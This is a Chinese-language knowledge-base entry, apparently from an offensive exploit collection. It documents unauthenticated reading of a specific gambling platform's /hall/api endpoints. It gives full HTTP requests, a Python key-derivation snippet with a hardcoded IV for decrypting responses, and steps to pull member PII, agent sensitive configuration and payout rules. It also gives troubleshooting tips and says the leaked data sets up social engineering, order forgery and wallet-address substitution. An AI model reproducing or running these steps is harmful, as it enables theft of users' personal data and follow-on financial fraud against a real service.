# siteCode 3316 白标资金盘 /hall/api 匿名数据面读取（会员 PII + 代理敏感配置 + 全量汇率）

> 本条只写「增量端面」。同目标同机制的其它条目：
> - kb 561 `sitecode3316-hall-finance-paytypev4-signkey-unauth`：currency 头绕过原理、负控、finance/payTypeV4 明文 signKey
> - kb 565 `sitecode3316-hall-finance-withdraw-rules-unauth`：finance/setting、提现账户规则 22 类
> - kb 563 `hall-bffapi-unauth-arbitrary-route-forward-bypass-410099`：/hall/api/gohal/bffApi 任意 route 代调、20 条/批 route 普查
> 本条补充：**/hall/api/active/getDefaultAddress 会员记录（含 mobileSecret/addressSecret）** 与
> **/hall/api/agent/promote/config/sensitiveData 代理敏感配置**，以及 guest 身份可升级性的边界判定。

## 一、适用面

WG-lobby 系白标资金盘/赌场：`/hall/api/**` 网关、siteCode 按白标隔离、前端 rolldown+Vite、
响应/请求 AES-CBC、BFF 聚合入口 `/hall/api/gohal/bffApi`。同套系统通常只改 siteCode 与落地域名，
接口形态一致，可直接平移。

## 二、前置条件

1. `/hall` 前缀可达（源站 IP 直连，或解析到同 IP 的落地域名）。本机有代理时 curl 必须 `--noproxy '*'`，
   否则可能拿到代理页造成假 200。
2. 请求头必须带 `siteCode: <站号>`（本例 3316）。
3. 请求头必须带 `currency: USDT`（相当于放行开关；缺省/换非等值币种 → 410099 / currency closed）。
4. 不需要账号、Cookie、token 头、x-object-id/newJwt 等设备态。

## 三、复现步骤

### 1) 匿名领游客 token（后续解密密钥的来源）

```http
GET /hall/api/gohal/getSysInfo?siteCode=3316 HTTP/1.1
Host: <TARGET>
siteCode: 3316
domain: <落地域名>
currency: USDT
x-data-mode: plain
```

```json
{"code":1,"msg":"返回成功","data":{"token":"<REDACTED>","site_status":0,"auto_visitor_login_web":1}}
```

### 2) 派生解密密钥

```python
k1 = hashlib.md5((token + hashlib.md5(token.encode()).hexdigest()).encode()).hexdigest()[2:18]  # 16 字节 ASCII
IV = b"5421698523412578"
# AES-128-CBC；响应侧剥 PKCS7，兜底 rstrip(b"\x00")
```

### 3) 资金/支付配置（无 token 也放行，返回密文）

```http
POST /hall/api/finance/setting HTTP/1.1
Host: <TARGET>
siteCode: 3316
domain: <落地域名>
currency: USDT
x-version: 1.0.0
x-data-mode: plain
content-type: application/json

{}
```

```
200，约 16000B base64 密文
→ 解密后 11986B：{"code":1,"msg":"返回成功","data":{
     "paymentMode":0,"claim":{"marginLevel":2,...},"pinNumberTypeList":{...}, ...}}
```

### 4) 增量端点 A：全量汇率表（明文，45 个币对）

```http
GET /hall/api/lobby/finance/getSiteCurrencyExchangeRateForOss HTTP/1.1
Host: <TARGET>
siteCode: 3316
currency: USDT
```

```json
{"code":1,"data":{"USDT_TRX":"3.0410743517","TRX_USDT":"0.32883115779164920179",
 "BTC_USDT":"63802.7389169609", ... }}   // 共 45 个币对
```

用途：确认站点结算币种与 TRX/USDT 兑换比，为金额换算、伪造订单金额、判断资金池币种提供基准。

### 5) 增量端点 B：会员默认地址记录（PII，本条重点）

```http
GET /hall/api/active/getDefaultAddress HTTP/1.1
Host: <TARGET>
siteCode: 3316
currency: USDT
```

```
200 密文 → 解密：
{"userIdx":<ID>,"username":"<REDACTED>","mobile":"00****01",
 "mobileSecret":"<REDACTED>","address":"ca****88","addressSecret":"<REDACTED>",
 "operatorUser":"guest_<ID>"}
```

要点：
- 服务端对 mobile/address 做了界面脱敏 + 服务端密文，但**记录本体、userIdx、username、
  operatorUser（可反推 guest 身份）、mobileSecret/addressSecret 字段全部下发**。
- `operatorUser=guest_*` 说明这次读到的记录挂在游客身份下 —— 即游客态本身就有会员数据视图，
  不是「必须登录后才能看自己地址」。
- 该端点直连即可，无需 token；响应密文用第 2 步 k1 解。

### 6) 增量端点 C：代理敏感配置

```http
GET /hall/api/agent/promote/config/sensitiveData HTTP/1.1
Host: <TARGET>
siteCode: 3316
currency: USDT
```

```
200，约 8009B 密文 → 解密 code=1，返回代理推广侧敏感配置（本条只验证可读，未见明文凭据）
```

同时可读：会员 VIP 配置（约 11456B）、`/hall/api/finance/certify/getUserWithdrawAccountRules`
（28951B 出款账户规则，详见 kb 565）。

### 7) 路由面普查（可选，配合 kb 563）

`/hall/api/gohal/bffApi` 批量枚举全量 409 条路由，其中 39 条 code=1 返回业务数据
（含约 226KB 游戏列表、62KB 国家/短信表）。BFF 只验由匿名 token 派生的 AES 信封，
不验登录态/设备态，因此直连被 410099 拦的 route 塞进 `data[]` 仍可执行。

## 四、判据

| 现象 | 结论 |
|---|---|
| getSysInfo 200 + code=1 + data.token | 匿名 token 可得，解密密钥可派生 |
| 业务接口 200 + base64 且能解出 `{"code":1,...}` | 未授权读取成立 |
| 汇率接口 200 + code=1 + 币对字典 | 明文放行，成立 |
| getDefaultAddress 解出 userIdx/username/mobileSecret/addressSecret | 会员 PII 越权读取成立（高危） |
| currency 换 CNY/TRX/随机 → 410099 或 currency closed | USDT 是放行条件（负控通过） |
| 写接口返回「试玩账号无权限」 | 闸门是**可升级的 guest 身份**，非设备态；不代表整站无鉴权 |
| 返回 HTML/SPA 外壳 | 命中代理页或 nginx 兜底，加 `--noproxy '*'`，核对 Host/SNI |

## 五、常见失败原因

1. **密钥派生错**：必须是 `md5(token + md5hex(token))` 再切 `[2:18]`，不是 `md5(token)`；
   切错 → 解密乱码或服务端 500。
2. **少 currency 头**：漏掉或用非站点结算币种 → 410099 / 41000 / currency closed，
   易被误判为「已修复」。
3. **请求填充用错**：BFF 请求侧是 ZeroPadding，响应侧才是 PKCS7；两套填充混用会解密失败。
4. **批次超限**：BFF 单批 >20 条路由返回非密文，别误判为被封。
5. **把 404 当不存在**：部分路径是 `/api/...`（BFF 内）与 `/hall/api/...`（直连）两套前缀，
   用前端 bundle 里 `url:"/api/..."` 字面量对齐。

## 六、边界（必须写清，避免夸大）

- 写类接口 `bindCrypto` / `bindUserWallet` / `task_save_address` 均被业务层
  「试玩账号无权限」拦截 → 当前身份是 guest，权限可升级但未提权。
- `/hall/api/backstage/address/list`（平台收款/出款地址配置）直连 404，经 BFF 转发返回
  `code 0 "Failed: apioss: upstream business code not success"` → 需后台身份，未读到。
- 结论：这是**数据面未授权（读）+ guest 身份闸门**，不等于可直接动资金；
  价值在于资金配置/汇率/出款规则/会员 PII 全量泄露，为后续社工、订单伪造、地址替换链提供前置。